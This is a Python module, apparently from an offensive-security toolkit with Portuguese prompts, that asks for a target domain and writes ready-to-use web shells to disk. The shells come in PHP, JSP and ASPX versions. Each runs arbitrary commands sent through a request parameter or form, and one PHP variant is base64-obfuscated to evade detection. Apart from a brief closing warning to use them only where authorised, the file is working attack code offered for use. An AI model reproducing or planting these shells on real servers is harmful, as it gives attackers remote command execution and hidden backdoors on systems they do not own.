import os
import subprocess
import json
from modules.utils import create_domain_structure

with open("config.json", "r") as f:
    config = json.load(f)

SEC_LISTS_PATH = config["seclists_path"]
OUTPUT_DIR = config["output_directory"]

def generate_php_shell(target, domain_path):
    try:
        print("\n🔨 Gerando Web Shell PHP...")
        shells_dir = os.path.join(domain_path, "shells", "php")
        os.makedirs(shells_dir, exist_ok=True)
        

        basic_shell = os.path.join(shells_dir, "basic_shell.php")
        with open(basic_shell, "w") as f:
            f.write('<?php system($_GET["cmd"]); ?>')
        print("✅ Shell básico gerado!")
        
 
        advanced_shell = os.path.join(shells_dir, "advanced_shell.php")
        with open(advanced_shell, "w") as f:
            f.write('''<?php
if(isset($_POST['cmd'])) {
    $output = '';
    if(function_exists('exec')) {
        exec($_POST['cmd'], $output);
        $output = implode("\\n", $output);
    } elseif(function_exists('shell_exec')) {
        $output = shell_exec($_POST['cmd']);
    } elseif(function_exists('system')) {
        ob_start();
        system($_POST['cmd']);
        $output = ob_get_clean();
    } elseif(function_exists('passthru')) {
        ob_start();
        passthru($_POST['cmd']);
        $output = ob_get_clean();
    }
    echo "<pre>$output</pre>";
}
?>
<form method="POST">
<input type="text" name="cmd" style="width:500px">
<input type="submit" value="Execute">
</form>
''')
        print("✅ Shell avançado gerado!")
        
     
        obfuscated_shell = os.path.join(shells_dir, "obfuscated_shell.php")
        with open(obfuscated_shell, "w") as f:
            f.write('<?php eval(base64_decode("c3lzdGVtKCRfR0VUWyJjbWQiXSk7")); ?>')
        print("✅ Shell ofuscado gerado!")
        
        print(f"\n📁 Shells PHP salvos em: {shells_dir}")
        return True
        
    except Exception as e:
        print(f"❌ Erro ao gerar shells PHP: {str(e)}")
        return False

def generate_jsp_shell(target, domain_path):
    try:
        print("\n🔨 Gerando Web Shell JSP...")
        shells_dir = os.path.join(domain_path, "shells", "jsp")
        os.makedirs(shells_dir, exist_ok=True)
 
        basic_shell = os.path.join(shells_dir, "basic_shell.jsp")
        with open(basic_shell, "w") as f:
            f.write('''<%@ page import="java.io.*" %>
<%
    String cmd = request.getParameter("cmd");
    if (cmd != null) {
        Process p = Runtime.getRuntime().exec(cmd);
        OutputStream os = p.getOutputStream();
        InputStream in = p.getInputStream();
        DataInputStream dis = new DataInputStream(in);
        String disr = dis.readLine();
        while ( disr != null ) {
            out.println(disr);
            disr = dis.readLine();
        }
    }
%>
''')
        print("✅ Shell básico gerado!")
        
   
        advanced_shell = os.path.join(shells_dir, "advanced_shell.jsp")
        with open(advanced_shell, "w") as f:
            f.write('''<%@ page import="java.io.*,java.util.*,java.net.*,java.sql.*,java.text.*" %>
<%!
    static String execute(String cmd) {
        StringBuilder sb = new StringBuilder();
        try {
            Process p = Runtime.getRuntime().exec(cmd);
            BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
            String line;
            while ((line = br.readLine()) != null) {
                sb.append(line).append("\\n");
            }
        } catch (Exception e) {
            sb.append("Error: ").append(e.getMessage());
        }
        return sb.toString();
    }
%>
<html>
<head><title>JSP Shell</title></head>
<body>
    <form method="POST">
        <input type="text" name="cmd" size="50">
        <input type="submit" value="Execute">
    </form>
    <pre>
<%
    String cmd = request.getParameter("cmd");
    if (cmd != null) {
        out.println(execute(cmd));
    }
%>
    </pre>
</body>
</html>
''')
        print("✅ Shell avançado gerado!")
        
        print(f"\n📁 Shells JSP salvos em: {shells_dir}")
        return True
        
    except Exception as e:
        print(f"❌ Erro ao gerar shells JSP: {str(e)}")
        return False

def generate_aspx_shell(target, domain_path):
    try:
        print("\n🔨 Gerando Web Shell ASPX...")
        shells_dir = os.path.join(domain_path, "shells", "aspx")
        os.makedirs(shells_dir, exist_ok=True)
        
     
        basic_shell = os.path.join(shells_dir, "basic_shell.aspx")
        with open(basic_shell, "w") as f:
            f.write('''<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>
<script runat="server">
    protected void Page_Load(object sender, EventArgs e)
    {
        string cmd = Request.QueryString["cmd"];
        if (!string.IsNullOrEmpty(cmd))
        {
            ProcessStartInfo psi = new ProcessStartInfo();
            psi.FileName = "cmd.exe";
            psi.Arguments = "/c " + cmd;
            psi.RedirectStandardOutput = true;
            psi.UseShellExecute = false;
            Process p = Process.Start(psi);
            string output = p.StandardOutput.ReadToEnd();
            Response.Write("<pre>" + Server.HtmlEncode(output) + "</pre>");
        }
    }
</script>
''')
        print("✅ Shell básico gerado!")
        

        advanced_shell = os.path.join(shells_dir, "advanced_shell.aspx")
        with open(advanced_shell, "w") as f:
            f.write('''<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>
<!DOCTYPE html>
<html>
<head>
    <title>ASPX Shell</title>
    <style>
        body { font-family: monospace; background: #f0f0f0; }
        .output { background: #fff; padding: 10px; border: 1px solid #ccc; }
    </style>
</head>
<body>
    <form runat="server">
        <asp:TextBox ID="cmdTextBox" runat="server" Width="500px" />
        <asp:Button ID="executeButton" runat="server" Text="Execute" OnClick="ExecuteCommand" />
    </form>
    <div class="output">
        <asp:Literal ID="outputLiteral" runat="server" />
    </div>
</body>
</html>
<script runat="server">
    protected void ExecuteCommand(object sender, EventArgs e)
    {
        try
        {
            ProcessStartInfo psi = new ProcessStartInfo();
            psi.FileName = "cmd.exe";
            psi.Arguments = "/c " + cmdTextBox.Text;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            psi.UseShellExecute = false;
            Process p = Process.Start(psi);
            string output = p.StandardOutput.ReadToEnd();
            string error = p.StandardError.ReadToEnd();
            outputLiteral.Text = "<pre>" + Server.HtmlEncode(output + error) + "</pre>";
        }
        catch (Exception ex)
        {
            outputLiteral.Text = "<pre>Error: " + Server.HtmlEncode(ex.Message) + "</pre>";
        }
    }
</script>
''')
        print("✅ Shell avançado gerado!")
        
        print(f"\n📁 Shells ASPX salvos em: {shells_dir}")
        return True
        
    except Exception as e:
        print(f"❌ Erro ao gerar shells ASPX: {str(e)}")
        return False

def run():
    print("\n🔨 Gerador de Web Shells")
    print("=" * 50)
    print("\nEste módulo gera diferentes tipos de web shells:")
    print("\n1. PHP Web Shells")
    print("   - Shell básico com system()")
    print("   - Shell avançado com interface web")
    print("   - Versão ofuscada para bypass")
    
    print("\n2. JSP Web Shells")
    print("   - Shell básico com Runtime.exec()")
    print("   - Shell avançado com recursos extras")
    print("   - Suporte a múltiplos comandos")
    
    print("\n3. ASPX Web Shells")
    print("   - Shell básico em C#")
    print("   - Shell avançado com interface moderna")
    print("   - Tratamento de erros robusto")
    
    target = input("\n📌 Digite o domínio alvo: ")
    if not target:
        print("❌ Alvo não pode estar vazio!")
        return
    
    domain_path = create_domain_structure(target)
    shells_generated = []
    
    while True:
        print("\n🔨 Tipos de Web Shells Disponíveis:")
        print("1. PHP Web Shells")
        print("2. JSP Web Shells")
        print("3. ASPX Web Shells")
        print("0. Voltar ao menu principal")
        
        choice = input("\nEscolha uma opção (0-3): ")
        
        if choice == "0":
            break
            
        if choice == "1":
            print("\n📝 Shells PHP incluem:")
            print("- Comando simples via GET")
            print("- Interface web completa")
            print("- Versão ofuscada")
            
            if generate_php_shell(target, domain_path):
                shells_generated.append("php")
                
        elif choice == "2":
            print("\n📝 Shells JSP incluem:")
            print("- Execução via Runtime")
            print("- Interface web amigável")
            print("- Suporte a múltiplos métodos")
            
            if generate_jsp_shell(target, domain_path):
                shells_generated.append("jsp")
                
        elif choice == "3":
            print("\n📝 Shells ASPX incluem:")
            print("- Execução via Process")
            print("- Interface moderna")
            print("- Tratamento de erros")
            
            if generate_aspx_shell(target, domain_path):
                shells_generated.append("aspx")
                
        else:
            print("\n❌ Opção inválida! Tente novamente.")
            continue
        
        next_choice = input("\n⚡ Deseja gerar outro tipo de shell? (s/n): ").lower()
        if next_choice != 's':
            break
    

    if shells_generated:
        print("\n📊 Resumo da Geração")
        print("=" * 50)
        shells_dir = os.path.join(domain_path, "shells")
        
        print(f"\n📁 Diretório base: {shells_dir}")
        print("🛠️ Shells gerados:")
        
        for shell_type in shells_generated:
            shell_dir = os.path.join(shells_dir, shell_type)
            shells = os.listdir(shell_dir)
            print(f"\n{shell_type.upper()}:")
            for shell in shells:
                print(f"  • {shell}")
        
        print("\n⚠️ ATENÇÃO:")
        print("- Use estas shells apenas em ambientes autorizados")
        print("- Mantenha os arquivos seguros")
        print("- Remova após o uso")
    else:
        print("\n⚠️ Nenhuma shell foi gerada.")
    
    print("\n🔄 Retornando ao menu principal...")
